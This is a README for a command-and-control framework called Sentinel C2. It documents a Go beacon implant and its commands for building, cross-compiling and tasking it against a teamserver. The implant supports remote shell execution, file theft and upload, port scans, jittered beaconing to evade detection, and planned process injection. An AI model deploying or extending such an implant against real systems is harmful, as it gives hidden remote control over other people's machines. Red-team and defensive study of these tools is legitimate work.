# Sentinel C2

Sentinel C2 is a lightweight command-and-control framework with a Python teamserver, a Go beacon implant, and a Python operator CLI. It provides encrypted agent tasking over HTTP(S), persistent state in SQLite, and a small but functional operator workflow for registration, task dispatch, result collection, and audit.

## Features

- **Teamserver (Python, stdlib + `cryptography`)**
  - Agent endpoints for registration, beaconing, and result submission
  - Operator API with bearer-token authentication
  - SQLite persistence for agents, tasks, results, operators, and audit events
  - Per-agent AES-256-GCM traffic encryption
  - Operator-attributed audit logging
  - Agent notes/tags, task cancellation, audit/event listing
  - Optional HTTPS listener (self-signed cert generation)

- **Implant (Go, no third-party dependencies)**
  - HTTP(S) beaconing with jittered sleep
  - Encrypted task envelope (AES-256-GCM, per-agent derived key)
  - Persistent agent ID (stable across restarts by default)
  - Exponential backoff on registration/beacon failures
  - Kill-date support
  - Cross-platform build (Linux/Windows, amd64/arm64), static binary build

- **Operator CLI (Python, stdlib)**
  - Server status and agent listing
  - Task queueing and result polling
  - Interactive agent shell
  - Audit/notes/tags/task cancellation/operator management commands

## Architecture

### Transport
- Agent registration: `POST /a/r`
- Agent beacon (task pull): `POST /a/b`
- Agent results: `POST /a/x`
- Operator API: `/op/*` (Bearer token required)

### Encryption
- Master key: 32-byte random key generated on first server run (stored in DB and written to `.master_key`)
- Per-agent key: `SHA-256(master_key || "|" || agent_id)`
- Payload encryption: AES-256-GCM
- AAD: agent ID is bound as associated data

### Task lifecycle
1. Operator queues a task (`pending`)
2. Agent beacons and receives pending tasks (`dispatched`)
3. Agent executes tasks and posts results (`completed`)
4. Operator retrieves task/result records via API/CLI

## Project layout

```text
.
├── README.md
├── agent/                  # Go implant source
│   ├── main.go
│   ├── comms/
│   ├── cryptoutil/
│   ├── sysinfo/
│   └── tasks/
├── bin/
│   └── agent               # Prebuilt static Linux amd64 agent
├── client/
│   └── cli.py              # Operator CLI
├── scripts/
│   └── build_agent.sh      # Build script (embeds server/key defaults)
└── server/                 # Teamserver
    ├── server.py
    ├── db.py
    ├── crypto.py
    └── config.py
```

Runtime files created by the server (default): `c2.db`, `.operator_token`, `.master_key`, `logs/teamserver.log`, `certs/`.

## Requirements

- Python 3.10+ (tested with Python 3.14)
- Python package: `cryptography` (for server-side AES-GCM)
- Go 1.22+ (for building the agent)

## Quick start

### 1. Start the teamserver

```bash
cd /home/kali/c2
python3 -m server.server --host 127.0.0.1 --port 8080
```

On first run the server generates and stores:
- operator token (`.operator_token`)
- master key (`.master_key`)
- SQLite DB (`c2.db`)

Optional HTTPS listener:

```bash
python3 -m server.server --host 0.0.0.0 --port 8443 --ssl
```

### 2. Build an agent (optional; a prebuilt Linux amd64 binary is in `bin/agent`)

```bash
cd /home/kali/c2
./scripts/build_agent.sh -s http://127.0.0.1:8080 -o bin/agent-linux-amd64
```

The build script reads `.master_key` automatically if `-k` is not provided.

Cross-compile examples:

```bash
./scripts/build_agent.sh -s http://10.0.0.5:8080 --goos windows --goarch amd64 -o bin/agent.exe
./scripts/build_agent.sh -s http://10.0.0.5:8080 --goos linux --goarch arm64 -o bin/agent-arm64
```

### 3. Run the agent

```bash
cd /home/kali/c2
./bin/agent -server http://127.0.0.1:8080 -key "$(cat .master_key)" -sleep 2 -jitter 0
```

Useful agent flags/env vars:

- `-server` / `C2_SERVER` — teamserver base URL
- `-key` / `C2_MASTER_KEY` — master key (hex)
- `-sleep` / `C2_SLEEP` — beacon interval seconds
- `-jitter` / `C2_JITTER` — jitter percent
- `-insecure` / `C2_INSECURE` — skip TLS verification (default: true, useful for self-signed certs)
- `-id-file` / `C2_ID_FILE` — path to persist agent ID
- `-no-persist-id` — do not persist agent ID to disk
- `-kill-date` / `C2_KILL_DATE` — kill date (`YYYY-MM-DD`, UTC)

### 4. Operate

```bash
cd /home/kali/c2
export C2_SERVER=http://127.0.0.1:8080
export C2_OPERATOR_TOKEN=$(cat .operator_token)

python3 client/cli.py status
python3 client/cli.py agents
python3 client/cli.py task <AGENT_ID> sysinfo --wait
python3 client/cli.py task <AGENT_ID> shell --cmd "id && uname -a" --wait
python3 client/cli.py shell <AGENT_ID>
```

## Supported task types

| Type | Payload | Description |
|---|---|---|
| `shell` | `{"cmd":"..."}` | Execute a shell command (`/bin/sh -c` or `cmd.exe /C`) |
| `exec` | `{"cmd":"...","args":["..."]}` | Execute a binary directly (no shell) |
| `sysinfo` | `{}` | Collect host/process/runtime info |
| `whoami` | `{}` | Current user/uid/gid/host/cwd/pid |
| `ps` | `{}` | Process listing |
| `pwd` | `{}` | Current working directory |
| `cd` | `{"path":"..."}` | Change agent working directory |
| `ls` | `{"path":"."}` | List directory |
| `cat` | `{"path":"...","max_bytes":200000}` | Read a file |
| `download` | `{"path":"..."}` | Read a file and return base64 content |
| `upload` | `{"path":"...","content_b64":"..."}` | Write a file to disk |
| `mkdir` | `{"path":"..."}` | Create directory |
| `rm` | `{"path":"..."}` | Remove file/directory |
| `env` | `{}` | Environment variables |
| `getenv` | `{"key":"..."}` | Read an environment variable |
| `setenv` | `{"key":"...","value":"..."}` | Set an environment variable |
| `netstat` | `{}` | Network connections/listeners |
| `ifconfig` | `{}` | Network interfaces |
| `portscan` | `{"host":"...","ports":[80,443],"timeout_ms":500}` | TCP connect scan |
| `sleep` | `{"seconds":N}` | Update beacon interval |
| `jitter` | `{"percent":N}` | Update jitter percent |
| `exit` | `{}` | Terminate the agent |

## Operator CLI

```bash
python3 client/cli.py status
python3 client/cli.py agents
python3 client/cli.py agent <AGENT_ID>
python3 client/cli.py task <AGENT_ID> <TYPE> [key=value ...] [--cmd "..."] [--wait]
python3 client/cli.py tasks [--agent-id <AGENT_ID>]
python3 client/cli.py result <TASK_ID>
python3 client/cli.py results [--task-id N] [--agent-id <AGENT_ID>]
python3 client/cli.py audit [--limit 100]
python3 client/cli.py note <AGENT_ID> "note text"
python3 client/cli.py tags <AGENT_ID> "tag1,tag2"
python3 client/cli.py cancel <TASK_ID>
python3 client/cli.py operators
python3 client/cli.py operators --name <name> --role operator|admin|viewer
python3 client/cli.py shell <AGENT_ID>
```

Interactive shell built-ins: `:sysinfo`, `:ps`, `:info`, `:sleep N`, `:jitter N`, `:download <remote>`, `:upload <local> <remote>`, `:exit-agent`.

## Operator API

All `/op/*` endpoints require `Authorization: Bearer <token>`.

- `GET /op/status` — server status
- `GET /op/agents` — list agents
- `GET /op/agents/<id>` — agent detail + recent tasks
- `POST /op/agents/<id>/note` — set agent note
- `POST /op/agents/<id>/tags` — set agent tags
- `POST /op/task` — queue task (`{"agent_id","type","payload"}`)
- `GET /op/tasks?agent_id=<id>` — list tasks
- `GET /op/tasks/<task_id>` — task + results
- `POST /op/tasks/<task_id>/cancel` — cancel a pending task
- `GET /op/results?task_id=<id>&agent_id=<id>` — list results
- `GET /op/audit?limit=100` — audit/event log
- `GET /op/operators` — list operators (admin)
- `POST /op/operators` — create operator token (admin)

## Operational notes

- The agent beacons on a jittered interval to avoid fixed-period check-ins.
- Agent IDs are persisted by default so a restarted implant keeps the same identity.
- On repeated failures the agent backs off exponentially (capped) before retrying.
- Tasking/results are encrypted at the application layer (AES-256-GCM) in addition to optional TLS transport.
- The Go agent has no third-party dependencies and can be cross-compiled for common targets.
- For self-signed TLS listeners, run/build the agent with `-insecure` (default) or configure a trusted certificate workflow.

## Current scope / roadmap

Implemented: encrypted HTTP(S) beaconing, persistent agent identity, jitter/backoff/kill-date, task queueing, audit logging, basic multi-operator records, file transfer and recon/task execution primitives.

Not yet implemented (next steps for broader parity with mature C2 platforms): malleable HTTP profiles and profile rotation, mTLS/cert pinning, DNS/SMB/TCP/pivot transports, SOCKS/proxying, in-memory execution/process injection, staged loaders, plugin/BOF-style extension system, full RBAC/session UI, and automated CI/packaging tests.
